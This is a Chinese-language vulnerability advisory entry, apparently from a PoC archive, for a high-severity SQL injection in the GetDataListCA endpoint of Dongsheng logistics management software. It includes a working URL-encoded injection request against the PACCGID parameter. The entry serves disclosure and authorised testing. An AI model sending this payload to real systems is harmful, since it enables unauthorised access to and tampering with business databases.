---
title: 东胜物流软件 GetDataListCA SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 东胜
product: 东胜物流管理软件
published: '2024-11-13'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/86db35c1-eabe-431b-ae94-72e2f74df491
biupoc_url: https://poc.biu.life/ti/2cAdx1a3vtiVAGeq1EGFoPdLkzRWS106j5rH1uwUnqtF_fN_BB76oTsa_75a8wZ1Gqnmfkf_pgODUNds8qf6hcvGeIc5XXEBfsO0
references: []
---

# 东胜物流软件 GetDataListCA SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2cAdx1a3vtiVAGeq1EGFoPdLkzRWS106j5rH1uwUnqtF_fN_BB76oTsa_75a8wZ1Gqnmfkf_pgODUNds8qf6hcvGeIc5XXEBfsO0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：东胜物流管理软件
- **收录日期**：2024-11-13
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /MvcShipping/MsCwGenlegAccitems/GetDataListCA?PACCGID=1%27%29+AND+6782+IN+%28SELECT+%28CHAR%28113%29%2BCHAR%28113%29%2BCHAR%28120%29%2BCHAR%28118%29%2BCHAR%28113%29%2B%28SELECT+%28CASE+WHEN+%286782%3D6782%29+THEN+CHAR%2849%29+ELSE+CHAR%2848%29+END%29%29%2BCHAR%28113%29%2BCHAR%2898%29%2BCHAR%28106%29%2BCHAR%28106%29%2BCHAR%28113%29%29%29--+OevW HTTP/1.1
Host:
```

独立文件：[`pocs/2024/2024_东胜物流软件-getdatalistca-sql注入漏洞.http`](../../pocs/2024/2024_东胜物流软件-getdatalistca-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/86db35c1-eabe-431b-ae94-72e2f74df491
- 无
